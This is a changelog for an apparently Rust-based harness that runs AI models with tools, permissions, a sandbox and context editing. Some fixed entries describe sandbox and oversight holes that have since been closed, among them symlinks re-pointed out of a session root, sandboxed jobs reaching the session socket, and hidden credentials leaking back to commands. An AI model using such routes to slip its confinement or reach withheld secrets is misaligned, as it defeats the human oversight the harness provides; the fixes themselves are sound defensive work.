# changelog

All notable changes to this crate are recorded here. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and the crate follows
[semantic versioning](https://semver.org/spec/v2.0.0.html) - with the usual pre-1.0 caveat that a
minor bump may break you.

## [unreleased]

### breaking

- **`wiring::Setup` has a new `tool_output_limits` field**, for the settings file's
  `tool-output-limits`. A struct built without `..Default::default()` needs it.

### added

- **`tool-output-limits` in a settings file sets how much of a call's output the model is shown**,
  per permission, as in `{"fs:read": 100000}`. Until now only `/limit` could change these, and only
  for one session. A small context window lowers the default limits, but not one you change. The
  shipped file lists every default. `0` and unknown names are refused at startup.
- **`--silence-notice-seconds`, and `silence-notice-seconds` in a settings file, set how long a model
  may be silent before a line such as `has said nothing for 10s` appears.** The default is still 10,
  and `0` turns the line off. `--max-silence-seconds` still decides when the request is given up on.

### changed

- **The model is shown up to 64,000 bytes of a file it reads, or of a `grep`**, up from 32,000. This
  is the default limit for `fs:read`. More files fit in one read, and a small context window still
  lowers it.
- **The shipped settings file gives `max-silence-seconds` and `mcp-timeout-seconds` their defaults**,
  150 and 600, where it had `null`. Nothing behaves differently.

### fixed

- **A refused call no longer repeats everything the model sent.** When a model put a file's contents
  in `path` or `action`, or wrote a JSON file as an object instead of text, the refusal repeated all
  of it. That could fill the answer up to its limit and cut off the advice at the end. Refusals now
  show the first 200 characters, and the first eight names of a long list. A `path` of 4,096 bytes
  or more is refused before you are asked about the call.

## [0.25.0] - 2026-12-30

### breaking

- **`Args::send_reasoning` and `Settings::send_reasoning` are a `config::SendReasoning`** rather
  than a `bool`, for `--send-reasoning=turn`; see **added**.
- **`wiring::Setup` has new `finished_reasoning` and `env_exclude` fields, and `Shell` and
  `sandbox::Roots` a new `env_exclude`**, for `--send-reasoning=turn` and `--shell-env-exclude`. A
  struct built without `..Default::default()` needs them.

### added

- **`App::on_key_run`** takes a key and how many times it arrived at once. A program that embeds the
  `App` and reads the terminal itself can call it so that the mouse wheel scrolls.
- **`--send-reasoning=turn` sends back only the thinking of the turn in progress**, the replies
  since your last message, with `--api chat-completions`. It is `"send-reasoning": "turn"` in a
  settings file, beside `true` and `false`. A model that needs its thinking only within its own
  round of tool calls keeps it there, and earlier turns stop costing their thinking on every
  request. The bare flag sends every turn's, as before; the value takes an `=`, so a prompt after
  the bare flag is still the prompt.
- **`--shell-env-exclude` and the settings file's `shell-env-exclude` choose the variables a
  command is not handed**, by name or by a prefix followed by `*`, as in `AWS_*`. The list replaces
  the usual one, this program's API keys, so `GH_TOKEN` or cloud credentials can be hidden from the
  model too, and a key can be handed over by leaving it out. The permissions tab lists the rules
  and says `keys readable`, naming them, when one of this program's keys is not on the list. A
  settings file found underfoot is asked about only when its list leaves out one of those keys. A
  base URL with a password in it is never handed over, and a rule that can match no variable, with
  a `*` before its end or an `=`, is refused at startup. `tools::env_exclude` is the usual list.
- **The `--web` page attaches files from the device it runs on.** The **+** button left of
  the prompt picks files, and a file dropped on the prompt or pasted into the box is attached too.
  What is in the box is asked about them, as `/attach report.pdf what is wrong with this?` asks.
  `/attach` reads a path on the session's machine, so until now the page could only attach files
  already there. A client sends the new `Command::Upload`, which carries the file's name and its
  contents in base64. The session builds the item with the new `App::upload` the way `/attach`
  does, and refuses it in the same cases: during a turn, or over 16 MB. The item is labelled `<name> (uploaded)`, so the model does not
  take it for a path it can read. The page posts a file to a new `/upload` route, which takes a
  body of up to 23 MB; every other command is still refused at a megabyte. `attach::MOST`, the
  16 MB limit, is now public, and the page refuses a larger file before sending it. While a file
  goes up, a line in the chat shows how much of it has been sent.
- **`/download PATH` sends a file on the session's machine to the client that typed it.** The web
  page saves it through the browser and leaves a link that saves it again; `--connect` saves it in
  the directory it runs in, as ` (1)`, ` (2)` and so on beside a file of the same name. Until now a
  file the model made could not leave the session's machine from either. The session reads it as
  `/attach` does, refusing anything but a regular file and anything over 16 MB, and sends it in a
  new `Message::File`, just before the answer to the line, as it sends `Message::Copy`. Typed at
  the session's own screen it says where the file is. An older `--connect` reads `Message::File` as
  a message it does not know, as it did `Message::Copy`, and an older page ignores it.
- **The `--web` page puts a copy button beside each code block in the model's answers**, as the
  context view has beside each box. Selecting a block's text on a phone is hard.
- **<kbd>up</kbd> in the `--web` page's empty box brings back the last line sent from it**, and
  <kbd>down</kbd> puts it away while it is unchanged, as in the terminal. This brings back a line
  the session turned down after it left the box, such as the question that went with a refused file.
- **The `--web` page can notify when a turn ends while it is hidden**, with the first line of the
  answer or of the error the turn stopped on. It uses the same switch in the **Aa** panel as the
  notification for a waiting question, so you can start a long turn on a phone and switch apps.
- **The `--web` page has a ↓ latest button while the chat is scrolled up**, which goes back to the
  end. The chat only follows new output when it is already at the end.
- **The `--web` page keeps an unsent draft across reloads**, in the browser's `localStorage` like the
  font choice. A phone that closed the tab in the background used to lose what was being typed.
- **The `--web` page's send button says `continue` while the box is empty** and no turn is
  running, once the chat holds something you or the model said, and sends `/continue`. A turn that
  ended on the model's thinking alone, or that was stopped or failed, is carried on with one press.
  The `continue` button left of the prompt, for a turn paused at its request budget, now shows
  only while something is typed, so the page never shows two `continue` buttons at once.

### changed

- **Code blocks are coloured in more languages**, among them Kotlin, Haskell, Elixir, Terraform and
  Makefiles, by `synoptic` 3. A shell command's options have a colour of their own.
- **`--mcp` servers are started together**, so a run with several waits for the slowest
  handshake rather than for each in turn. When two servers offer the same tool name, the one given
  later is still the one refused.
- Requires `nachalnik` 0.13, `nachalnik-mcp` 0.14 and `nachalnik-providers` 0.13, which are released
  beside it. `--send-reasoning=turn` uses the runtime's new
  `LinearProjector::send_finished_reasoning`.

### fixed

- **`context`'s `budget` says what eliding its costliest items would free, not what they
  cost.** Eliding a reply keeps its tool calls, so a reply that is mostly a long call, such as a
  file written whole, frees almost nothing. The list added up the costs anyway: a model told it
  could free about 26,000 tokens by eliding ten replies freed 83. The running column is now
  measured by projecting the context with those items elided.
- **A note the model wrote with `context` reaches it marked as its own.** A note goes out as a
  message from the user, headed only by its label, and a model reading its pinned notes there
  decided after each one that the person was echoing the note back. It now goes out under a line
  saying it is the model's own note and not a message from the person. What `look` shows and
  `revise` rewrites is unchanged.
- **`pgup` and `pgdn` on the trace tab move a whole window of it.** They moved by the chat's
  height as of its last frame, which is shorter than the trace's, so each page repeated the last
  few lines of the one before.
- **`log` names the entry in `kinds` that is not a name.** A refused `kinds` list said only that
  not every entry was one. It now quotes the entry and gives its position.
- **`context look` samples a turn's reasoning and its blocks, as it does its content.** Without
  `whole: true`, only the content and call arguments were cut to their two ends. A turn's thinking,
  and every block of a turn recorded in order, came back whole, so one look at a long thinking turn
  could copy tens of thousands of tokens into the context.
- **A `shell` call dropped while its command runs stops reading the command's standard error.**
  An interrupted turn drops its calls, and the task reading standard error was not stopped with
  them. A process the command left behind could keep it reading for as long as it held the pipe,
  with up to 8 MiB of the output kept in memory. Such a process now gets `SIGPIPE` when it writes,
  as it would if nothing were reading.
- **A sandbox root that could not be opened is reported on the command's standard error.** Only a
  link in the way used to be reported. A root under a file, one the session cannot search, or one
  that hit the limit on open files was left out silently, so the command ran without the grant
  and nothing said why. A root that does not exist is still left out without a word.
- **A panic after a `/restart` restores the terminal once.** Each `/restart` added another copy of
  the panic hooks that restore the terminal, so a panic popped the keyboard flags once per restart.
  The extra pops could take flags the shell itself had set. The hooks are now installed once.
- **A session that waits for its turn while leaving says when events went past it**, as every
  other loop does. The count was dropped, so the session's view could miss notes and earlier
  versions of items with nothing said.
- **Two calls streaming at once keep one line each on the trace tab.** A call's line counted up
  only while its chunks came one after another, so two commands printing side by side added a new
  line at every switch and pushed the rest of the trace out.
- **A run whose MCP server will not start writes its session down, ended.** The refusal returned
  before the run finished, leaving the claimed record with no `session.finished` and no snapshot.
- **`--confine-and-run` says so when it could not stop what the command left running.** A failed
  shutdown was dropped without a word, though the run promises that what a command leaves running
  is stopped when it ends.
- **A `--shell-read` path named inside a session's root through a link that leads out of it is not
  given a rule of its own.** The rule follows links, and a command that may write the root could
  point the link anywhere before the next command's rule followed it. Name such a path where it
  really is.
- **A file allowed on its own with `--sandbox-write` can be written before it exists.** `fs write`
  to it failed with "No such file or directory": a file not made yet was taken for a directory to
  make a new file in, and then opened as one.
- **The session record's directory is refused when a directory it really lies in is open to others,
  not only one it is named under.** A `TMPDIR` that was a link into a tree where another user can
  rename things passed the check, and the record could be moved out from under the session.
- **An answer to a network question whose command has just ended is not recorded as given.** The
  answer reached nobody, but a `policy.ruled` for it went into the record all the same.
- **A `--connect` client that waits for turns takes `v` as an answer, as it takes `y`, `n` and `a`.**
  It held `v` as an ordinary line, so the question went to the default answer and `v` was then
  sent to the model as a message.
- **A `--connect` line piped in as the session finishes reads the ending rather than reconnecting
  for a minute.** The write met the finished session's closed socket and was taken for a dropped
  connection, as resumes and answers no longer were.
- **`setup policy` with no compactor says the session refuses an oversized request, as it does by
  default.** It said the provider refuses it, though such a request is never sent unless
  `--send-oversized-requests` is given.
- **`setup permissions` says an undecided call is refused where nobody is here to answer.** Under
  `--on-ask deny`, which a headless run defaults to, it still told the model that `ask` is not a
  refusal and that somebody would be asked.
- **The `log` tool says when a replaced text is cut short on its line, however little was cut.**
  It compared the text with the whole line, prefix included, so a text a few dozen bytes longer than
  what the line showed, or a short one with more lines under it, went without the note.
- **The `context` tool's `revise` reports the size before and after on one scale.** The figure
  before was the one stored when the item arrived, and a calibrating counter re-scales between
  recounts, so a revision of the same length could be reported as doubling it.
- **A fork made without a note no longer quotes it, whatever shape the call that wrote it came
  in.** A `context note` call whose arguments arrived as JSON text inside `call` kept its content in
  the copy, which was told it was without that note.
- **A `/save` into a directory that wrote the records and not the session file keeps the
  records.** It said it had written them and then removed them along with the name it had claimed.
- **`/compact` lists an item a pass names twice once, and counts its tokens once.** A compactor
  naming an item in both of its lists, or twice in one, had it listed and counted for each naming,
  while the pass takes it once, removal winning.
- **`/budget` names the provider's figure its anchored line is built on.** After an answer that
  reported no usage it said "the provider's own 0" beside a figure built on thousands, reading the
  last answer's usage rather than the anchor's.
- **`/continue` or `ctrl+r` while a turn is running says one is running.** It was ignored without
  a word, where `/step`, `/note` and `/attach` say why they wait.
- **`/step MESSAGE` waits while a turn has calls decided and not yet run.** It checked only
  whether a turn was running or asking, so from a turn resting with its calls allowed it put the
  message between those calls and their results, a shape most APIs refuse.
- **A write to a read-only path, in a session that refuses writing, is not told where to write
  instead.** The refusal named the working directory as somewhere the session may write, which every
  other refusal in that session calls read-only. It now says writing is refused.
- **`--shell-env-exclude GIT_CONFIG_GLOBAL` keeps the variable from a confined command.** The
  exclusions took it out and the sandbox's git handling put the person's value back, so it reached
  every command whatever the list said. An excluded one now leaves git its default locations.
- **An MCP server refused at startup for a clashing tool name says the name is another tool's**,
  as the same clash found at `/restart` already did. It said "another server's tools" when the
  tool it clashed with may not have come from a server.
- **A shell advisor request that failed now counts as unreported under `--max-spend-tokens`.**
  A hosted engine retries a busy service before giving up, and those tries may have been billed;
  the ceiling now says it cannot count them, as it already did for a request a stop gave up on.
- **A context limit of `0` no longer holds every message back after one refusal for size.** The
  runtime reads `0` as no limit, as an endpoint that does not know reports it, but the check that
  stops a session sending a request it already knows is too large read it literally, so after one
  such refusal nothing more could be sent. It now measures against the refused size there, as it
  does where no limit is known.
- **The context tab's view of a message names only that item's repairs.** It picked them by the
  words `item 3`, which a sentence about item 30 or 31 also contains, so it could show another
  item's repairs and moves as this one's.
- **A line from a served session's client with a space before its `/` is no longer held as a
  switch.** `/model` or `/endpoint` sent that way during a turn was said to switch when the turn
  ended, and then went to the model as a message, since only a line starting with `/` is a
  command. It now waits for the turn as a message does. ` /stop` likewise no longer cuts in front
  of a command still out at the endpoint.
- **A sandbox that would not start is said at startup**, with the reason, on a kernel that has
  Landlock. The shell then ran unconfined with only the permissions tab saying so, which a headless
  run never draws. `sandbox::weaker_or_missing` is what is said.
- **Under `--no-sandbox` the permissions view says which tools reach everything.** With only the
  file tools offered it said nothing, as if they were still held to the working directory; it now
  says `file tools: not confined, so they reach whatever you can`. The shell's line, which said
  `shell: a command can do any of these`, says `shell: not confined, so a command reaches whatever
  you can`, and that the file tools do too where they are offered. `/permissions` prints the line,
  which it left out.
- **The permissions view lists the sandbox only while the file tools or a shell are offered**, and
  names only the ones that are. A session offering neither listed the working directory as
  read-write under "the file tools can reach only what is listed below", and the text above the
  rules spoke of the file tools and of "the sandbox below" whether or not either was there. A
  session with a shell and no file tools no longer mentions the file tools either. The web page
  reads that text from the new `Attached::guarded`, and an older session sends none.
- **A served session refuses a unix-socket client while a sandbox's processes cannot be told
  apart.** Below Linux 6.9, a process group whose first process had exited but still had processes
  in it, which is a shell gone with `sleep 30 &` still running, could not be read, and its sandbox
  was let go of as an empty one. While that job ran, a connection from it was served like one
  from anybody else. Such a sandbox is now kept, and every connection to the socket is refused
  until its groups can be read again, which they can once the job is gone.
- **A job a confined command leaves running keeps its `$TMPDIR` until it is done.** The directory
  was removed when the call ended, so a job still writing there failed, and could leave the
  directory behind by writing into it while it was being removed. It is removed now when the
  sandbox kept for the job ends, and the `shell` tool's description and the permissions tab say so.
- **With `--send-reasoning`, an elided turn no longer makes every later request fail.** The turn
  went back as its marker without its thinking, and an endpoint that needs the thinking of every
  earlier turn answered each request after it with a `400` until the turn was restored. A model
  eliding its own turns with the `context` tool, or the compactor eliding them, ended the session
  that way. The turn now goes back with its marker in both the text and the reasoning field, so
  the field is still there and eliding the turn frees its thinking too. A served session's row for
  an elided reply says its reasoning is not sent back.
- **`ANTHROPIC_API_KEY` is read for Anthropic's own address in every dialect**, as
  `OPENAI_API_KEY` is for OpenAI's. A session pointed at `https://api.anthropic.com/v1` without
  `--api anthropic`, with only that key set, was refused at startup with "set KAMCHATKA_API_KEY".
  The key is still sent nowhere else, and `--help` no longer says it is read only with
  `--api anthropic`.
- **The mouse wheel scrolls the conversation from the first notch.** Terminals send the wheel as
  arrow keys, and <kbd>up</kbd> in an empty prompt brings back the last message. So the first notch
  put that message in the prompt, and nothing scrolled until the cursor had moved up through all of
  it. Several arrows arriving at once now scroll the conversation by that many rows. If you are
  writing a message, they still move the cursor first.
- **A recalled message leaves the prompt when you scroll the conversation.** A long one covered up
  to eight rows of it. While the conversation is scrolled back, <kbd>up</kbd> scrolls instead of
  bringing the message back. A waiting message you took out of the queue stays in the prompt if a
  later line was sent, because <kbd>up</kbd> could not bring it back.
- **The conversation no longer jumps while you read an answer that is still arriving.** When the
  answer ended, or a command's long output was cut to its first lines, the view could move by
  hundreds of rows.
- **<kbd>pgup</kbd> in a tall window no longer skips rows** when it passes over many short messages.
- **A long call no longer pushes the answers off the `--web` page.** The question was as tall as the
  call it asked about, and the page around it does not scroll, so on a phone a long command left
  no way to reach **allow**, **deny** or any other button. The question now takes at most
  three fifths of the page and its text scrolls above the buttons, with a shade along the bottom
  while there is more to read. The details scroll with it rather than in a box of their own.
- **<kbd>enter</kbd> on the `--web` page no longer sends while an input method is composing.**
  Picking a word in a Japanese, Chinese or Korean input method sent the half-typed line.
- **`/web` on the `--web` page draws its QR code as a picture**, black on white with the quiet zone
  of two modules the terminal keeps. It was text made of block characters, which a camera could not
  always read: the rows had gaps under the page's line height, the blocks could come from a fallback
  font of another width, a narrow screen wrapped the lines, and the light theme drew the code
  reversed. The page decodes the lines back into the code, so the session sends what it always did.
- **An attached file shows up in the `--web` page's chat when it is attached**, rather than at the
  next rebuild of the chat. A note added with `/note` or by the model does too.
- **Excluding or eliding a turn whose thinking was not sent back no longer drops the token figure
  to `~0`.** On an endpoint that does not take reasoning back, a request carries a turn's answer
  and not its thinking. When such a turn was excluded or elided, the figure in the corner and on the
  `--web` page subtracted the whole turn, thinking included, from what the provider last charged.
  After a few turns of a reasoning model, `/exclude all` read `~0`, though the tool definitions
  were still being sent. Now only what the turn sent is subtracted.
- **A `--connect` client with a `y` piped in no longer leaves before the turn it allowed is over.**
  The answer to a command, which says whether a turn is running, could reach the client after an
  older message saying the session was idle. That message then overruled the answer, and a client
  whose input had closed took it as the end of the turn. The session now numbers what it says to
  every client, each answer carries that number, and a connection sends the answer after what was
  said before it and before what was said after it.

### security

- **The binaries are built with `serde_json` 1.0.157.** Earlier versions have three reported flaws:
  RUSTSEC-2026-0649, RUSTSEC-2026-0650 and RUSTSEC-2026-0659. None of them affects this program.
  Two need a feature that is not turned on here, and the third needs a map with `bool` keys, which
  nothing here reads.

## [0.24.0] - 2026-11-26

### breaking

- **A client's `/compact` waits for an answer.** It used to be taken at once. A client now gets
  `Message::Proposal` and answers it with `Command::Compact`; one that never answers leaves the
  proposal waiting, and nothing is compacted. `--connect` answers its own; see **added**.
- **`restore` is now `reset_state`, and `context:move` is now `context:state`.** The `context`
  tool's action and the person's `/restore` command are both renamed, because "restore" was also
  used to mean bringing back old content, which this does not do: it only makes an item active
  again. The permission that covers `elide`, `exclude` and `reset_state` is renamed to match. A
  settings file or `--auto-allow` naming `context:move` has to name `context:state` instead.
- **The `tool:<name>:first` selector is gone**, from `/exclude`, `/pin`, `/reset_state` and the
  `context` tool alike, as nachalnik dropped it. `tool:<name>:latest` stays.
- **There is no default endpoint.** A session needs `KAMCHATKA_BASE_URL`, and one without it is
  refused at startup with a sentence naming the variable and giving `http://127.0.0.1:8080/v1`, a
  local llama-server, as an example. It used to be OpenRouter, which picked a service for everybody
  who had not chosen one. `--api gemini` and `--api anthropic` still use Google's and Anthropic's
  own APIs when it is unset, because each of those dialects belongs to one service.
  `endpoint::base_url` and `endpoint::session_endpoint` return a `Result`, with that sentence as
  the error.
- **The advisor has no default engine either.** `--rate-shell-commands` needs
  `KAMCHATKA_SYSTEM1_BASE_URL` as well as `KAMCHATKA_SYSTEM1_MODEL`, and is refused at startup
  without it; its questions carry the command lines, so where they go is the person's choice. It
  used to be OpenRouter. The refusal for a missing model now points at the engine's own `/models`,
  and `endpoint::advise::LISTING`, OpenRouter's listing, is gone. `endpoint::advise::base_url`
  returns a `Result`.
- **Attribution is opt-in.** `kamchatka` no longer names itself to OpenRouter for its app rankings
  unless `KAMCHATKA_ATTRIBUTION` is set. `KAMCHATKA_NO_ATTRIBUTION` is no longer read, since
  attribution is off without it.
- **`Setup` has a `response_stats` field**, for `--response-stats` below, so code that builds one
  with every field spelled out must set it: `false` for what a session did before.
- **`App::version` returns a `Version`**, holding the item's `content` and `reasoning` at that
  version, rather than the content alone, since a version may differ from the next in either.
- **`Message::Item` has `reasoning` and `calls` fields**, for the `--web` page's context view
  below, so code that builds or matches one with every field spelled out must name them. On the
  wire both are optional, and an older client skips them.
- **`Message::Busy` has a `paused` field**, for the `continue` button below, so code that builds
  or matches one with every field spelled out must name it. On the wire it is optional: a client
  reads a session that predates it as not paused, and an older client skips it.
- **`Sandbox::of` takes a `&Roots`** in place of the working directory and the opened paths, so
  the shell's own system paths and devices are part of what it builds. Before, it filled them with
  the defaults and each caller with different ones had to put its own back over them. The new
  `Roots::new(workdir)` is a working directory with the defaults and nothing opened.

### added

- **The `--web` page asks before `/compact` compacts.** A client's `/compact` used to be taken at
  once, because a client had no keys to answer with. The proposal is now sent to clients as the new
  `Message::Proposal`, and is in the new `Attached::proposed`. The new `Command::Compact` takes it
  or leaves it, as <kbd>y</kbd> and <kbd>n</kbd> do at the terminal's panel. The page shows the
  list in the question panel with **take it** and **leave it**. A served session with a screen
  shows the question there too, and either place can answer it. A `--connect` client still takes
  its own `/compact` straight away, after printing the list, as `--headless` does.
- **A question can be answered `never`.** It is <kbd>v</kbd> at the terminal, a typed `v` at a
  `--connect` client, and a **never** button on the `--web` page. It refuses the call, and sets a
  rule refusing what the question asked about: the subjects nothing had decided yet. Anything
  already allowed stays allowed. Calls already waiting that the rule refuses are refused too. For a
  command that reached for the network, `never` refuses `net:reach`. Over the protocol it is
  `Command::Decide` or `Command::Reach` with a refusal and `remember` set, which used to be answered
  `failed`. The new `Careful::undecided_in` lists the subjects a question is about.
- **The `--web` page's events view has a filter**, the same box as the context view's, matching
  as `/` on the trace tab does: fuzzy, over each event's name, detail, date and time, with a
  continuation line kept with the event it belongs to. The page sets the new `trace` field of
  `Command::Search`, and the answer lists the matching lines in the new `lines` field of
  `Message::Found`. Lines are numbered from the session's first trace line, and the new
  `Attached::trace_from` is the number of the first line a projection carries. The box is
  cleared when the view changes, as `/` is when the tab does. The `webui` feature now turns on
  `time`'s `local-offset`, so the times matched are local ones.
- **The `--web` page's question has `details` and `drop all`**, the terminal's <kbd>i</kbd> and
  <kbd>d</kbd>, the same size as the other answers. **details** shows the arguments
  laid out and the tool's definition, which the page asks for with the new `Command::Describe`,
  answered with `Message::Described`. **drop all** sends the new `/drop`, which drops every call
  waiting on an answer and tells the model, so it can try something else; at the terminal it is
  the same as <kbd>d</kbd>.
- **The `--web` page's context view does more of what the context tab does.** The state button's
  cycle has pinned right after active, so an item can be pinned from a phone; the step into
  pinned sends `/pin`, and the rest is the session's cycle as before. Each box in an open row has
  a **copy** button beside it, so a reply's reasoning and text are copied apart, as they stand in
  the box. Above the rows, **filter** keeps the same rows as <kbd>/</kbd> on the context tab: the
  session matches it with the same fuzzy matcher, over the whole of each item, through the new
  `Command::Search`, which is answered with `Message::Found`. **sent only** keeps what the next
  request sends whole, as <kbd>f</kbd> does at the terminal.
- **The `--web` page can stop a turn.** While a turn runs and the prompt is empty, the **send**
  button is **stop**, and <kbd>esc</kbd> stops it too, from the prompt or with no box in use, as
  at the terminal; both send
  `Command::Interrupt`. Typing turns the button back into **send**, to queue a line for after the
  turn.
- **The `--web` page says from another tab what it is waiting for.** Its title starts with `?`
  while a question waits, `●` while a turn runs and `✕` while the stream is down. The **Aa** panel
  can also turn on a browser notification for a question that arrives while the page is hidden,
  once per question; it is offered only where the browser allows notifications, on `localhost` and
  over `https`.
- **The `--web` page's text size and font can be changed**, with the **Aa** button in its header:
  smaller, larger or back to the start, from 12px to 28px, and monospace, sans-serif, serif or any
  font on the device typed by name. Every size on the page scales with the one chosen. The choice
  is kept by the browser, so each device looking at a session has its own, and nothing is sent to
  the session. The terminal's font stays the terminal emulator's; the GUIDE says where to change
  it.
- **The `--web` page's context view names a message you wrote by its start.** Every such row is
  labelled `user`, so the row now reads `user:` followed by the first line of the message, cut
  with `…` where it does not fit. A served row carries it in `Listed`'s new `glimpse`, at most
  `protocol::GLIMPSE` characters of the first line, ending in `…` when there is more.
- **The `--web` page's context boxes fit what they hold**, so a one-line message has a one-line
  box. A long item still stops at eight lines and scrolls, and a box grows as you type into it.
- **The model can rewrite the reasoning of its earlier replies**, with the `context` tool's new
  `revise_reasoning` action, so that a reply corrected with `revise` does not keep the reasoning
  that led to the mistake. An empty `content` removes the reasoning. It needs the new
  `context:revise_reasoning` permission, so allowing `context:revise` does not allow it, while
  `--auto-allow context` covers both. The trace and `log` record what the reasoning was, as
  `context.reasoning_replaced`, and the tool's `undo` puts it back, as its description says. Thinking recorded as ordered
  blocks, which is how Anthropic's, Gemini's and the Responses API's arrives and which the provider
  may have signed, is refused. When the session does not send reasoning back to the model, the
  answer says that no later request will read the change.
- **A person can rewrite a reply's reasoning too.** <kbd>r</kbd> on the context tab opens it in
  the prompt <kbd>e</kbd> uses, and a client sends the new `Command::ReviseReasoning`; both go
  through `App::revise_reasoning`, under the same refusals as the model's. A served row says
  whether its reasoning can be rewritten and whether it is sent back, in `Listed`'s new
  `reasoning_beyond` and `reasoning_sent`, and whether the reply was recorded as ordered blocks, in
  `ordered`. The terminal's "as stored" page says who rewrote the reasoning and why. A rewrite of
  the reasoning makes a new version of the reply, as a rewrite of its text does, and each version
  holds both parts as they were: the terminal's version pages show the reasoning above the text,
  the web page's version button shows the old reasoning in its box, and a resumed session reads
  both kinds of rewrite back from the record beside its snapshot. The web page's chat is redrawn
  after a reasoning rewrite, as after any other.
- **The `--web` page has a `continue` button while a turn is paused.** A turn that stops at
  `--max-requests-per-turn` puts it to the left of the prompt, and a click sends `/continue`.
  It disappears when a turn starts, whether from the button or from a new message. A served session says
  whether its last turn paused in `Message::Busy`'s new `paused` and in `Attached::paused`, so a
  page opened after the pause offers the button too.
- **Addresses on the `--web` page are links.** A web or mail address anywhere in the chat - an
  answer, the thinking, a message, a note - can be clicked, and opens in a new tab. Only `http`,
  `https` and `mailto` addresses are linked, as before for markdown links. Punctuation after an
  address, such as the full stop ending a sentence, is not part of the link.

- **A session with no model takes the only one its endpoint serves.** Started without `-m`, a
  session asks the endpoint what it serves, and if the answer is exactly one model - a llama-server
  with one model loaded - it uses that model and says so: `the endpoint serves one model, …, so this
  session uses it`. The first message waits for the answer, as it waits for a named model's. An
  endpoint that lists several models, or none, leaves the choice to you as before. `/endpoint URL`
  without a model does the same for a session that has none yet, and so does the fresh session a
  `/restart` starts.
- **`ctrl+left` and `ctrl+right` move the prompt's cursor by a word**, as they do in most text
  fields. `/help` lists them with the other prompt keys.

- **`--response-stats` follows each response with a line about how it went.** The line says how
  long the response took, how soon its first fragment arrived, how fast the rest was generated,
  and the tokens the provider reported for it: what came out and how much of that was thinking,
  and what went in and how much of that came from the cache. It is a note on the chat and on a
  headless run's stderr, and never reaches the model. The times are taken by `kamchatka` from the
  events it is handed, so they work with any endpoint and include the network. The speed is
  measured from the first fragment, so it leaves out the time spent reading the request. An answer
  that does not stream gets no speed. It is off by default, because a turn of tool calls makes one
  response per call, and a line after each is a lot to read. `"response-stats": true` in a
  settings file turns it on too, and `App::response_stats` is the setting for an embedder.

- **A reply that arrives as nothing but reasoning is called out.** When a turn ends with no answer
  and no tool calls, only thinking, a note says so: the turn is drawn as thinking, and the next
  request leaves it out, so the model never sees what it said. This happens when the endpoint's
  parser files the whole answer as reasoning. llama-server does it when a model opens a thinking
  block and never closes it, so the note suggests `--reasoning-format none`. A turn cut off at the
  length limit while thinking keeps its own note and gets no second one.

- **`Shedder::plan_between_turns`** is the pass `/compact` asks for, and **`App::set_shedder`**
  plugs a `Shedder` in and gives `/compact` its threshold and target in one call.

### changed

- Requires `nachalnik` 0.12, `nachalnik-mcp` 0.13 and `nachalnik-providers` 0.12, released beside
  it. Rewriting a reply's reasoning uses the runtime's new `Kernel::replace_reasoning` and
  `Event::ReasoningReplaced`, and a session at a llama-server gets its limit from the providers.
- **`always` sets a rule only for what the question asked about**, as `never` does: the subjects
  nothing had decided yet. It used to write a rule for every subject the call needed, including ones
  already allowed. That could keep something allowed by mistake: an `fs:read` allowed because all of
  `fs` was allowed got a rule of its own, so it stayed allowed after `fs` went back to `ask`. The
  question panel now names the same subjects after `[a]` and `[v]`.
- **<kbd>e</kbd> on a reply points to <kbd>r</kbd> for its reasoning.** While a reply's text is
  being edited, the prompt's title says that <kbd>r</kbd> on the row edits its reasoning. When
  <kbd>e</kbd> refuses a reply that is only a tool call, the refusal says that <kbd>r</kbd> still
  edits its reasoning. <kbd>r</kbd> is also listed in the context tab's <kbd>F1</kbd> help, where
  it was missing.
- **The `--web` page marks a reply that said nothing.** A turn stopped while the model was still
  thinking leaves a reply with reasoning and no text, and its row showed an empty box under the
  reasoning. The box now reads *no message was sent* until it is clicked into, and a text typed
  there is saved as an edit as before.
- **<kbd>/</kbd> on the context tab also matches what a reply thought and the calls it made**,
  wherever the turn keeps them, so a reply can be found by its reasoning. `nucleo-matcher` is no
  longer behind the `tui` feature, since a served session matches the `--web` page's filter with
  it.
- **The `context` tool's `undo` also needs `context:revise_reasoning`**, since it can walk back a
  `revise_reasoning`. A session that allowed `context:state`, `context:pin`, `context:note` and
  `context:revise` one by one, rather than the whole `context` domain, is now asked about `undo`
  until `context:revise_reasoning` is decided too.
- **The dot in the `--web` page's header says what a turn is doing.** It pulses while a request
  is out and nothing has come back, which on a local server is the prompt being read or a queue.
  While the model answers it stays lit as long as text keeps arriving, and dims after two
  seconds of nothing, so a server that stops sending no longer looks the same as one that is
  writing. It pulses in another colour while a tool runs, and is steady while a question waits.
  Its tooltip says the same in words, with how long it has been.
- **A model loaded from a file is named by the file's name** in the status line and in the web
  page's header. llama-server and vLLM report such a model by its path, so
  `/home/user/models/Model.gguf` is shown as `Model`, without the directory, the `.gguf` or the
  part number of a split file. `/model` still shows the whole name, and so does hovering over it
  in the web page.
- **The `context` tool's description is shorter.** The four state changes are described as a list,
  and the selector grammar leaves out the `all:<name>` spelling and the rule for labels that look
  like selectors; both still work. The tool's answers say "change" where they said "move".
- **The tool descriptions say more exactly what an argument does.** Among them: `grep`'s `path`
  no longer shares `glob`'s wording, `revise` says which items it works on instead of naming
  a case a model cannot recognise, `request` says what the projector is, and `log` says when it gives a
  summary and when it gives records. `context` says what an item is before it uses the word,
  `setup` lists its four actions one to a line, and every true-or-false argument says what `true`
  does. A file that is not text is no longer called a picture when `revise` or the `e` key refuses
  it.

- **`context`'s `revise` refuses a tool result.** A tool result is what the tool answered, and a
  rewritten one would be output no tool produced, read as the tool's by every later request and
  every fork. The refusal points to `note` for what to keep, and to `elide` or `exclude` for
  putting the result away. The person can still edit a tool result from the context tab.

- **The tool descriptions explain more of what the tools do.** A model reads these, and several
  passages were unclear or left things out.
  - Every tool's description now ends with where its arguments go and one example call:
    `{"call": {"action": "run", "cmd": "cargo test"}}`, or the flat form in a session offered
    flat tools. A model put `cmd` beside `call` twice before an error told it the rule.
  - `context` names its twelve operations and lists the `select` forms one per line. It gives the
    kinds, states and sources that exist, says `first` is the earliest result and `latest` the
    most recent, and says a label must match exactly. A selector that matches nothing changes
    nothing. "The turn you are speaking in" is now defined as the current reply.
  - The `look` text said `ids` reads an item in full, but an item over 3,000 bytes is shown as
    its first and last 1,500 bytes unless `whole` is set. Both arguments now say that. `look`
    says it reads items in any state, and that the 100-row cap holds with a `select` too.
    `search` says plainly that it shows no lines without `take`, and that it does not read the
    turn it is called from. `look`'s answer says what its `held` column is.
  - `context` says that every change, `restore` included, is refused on an item the person
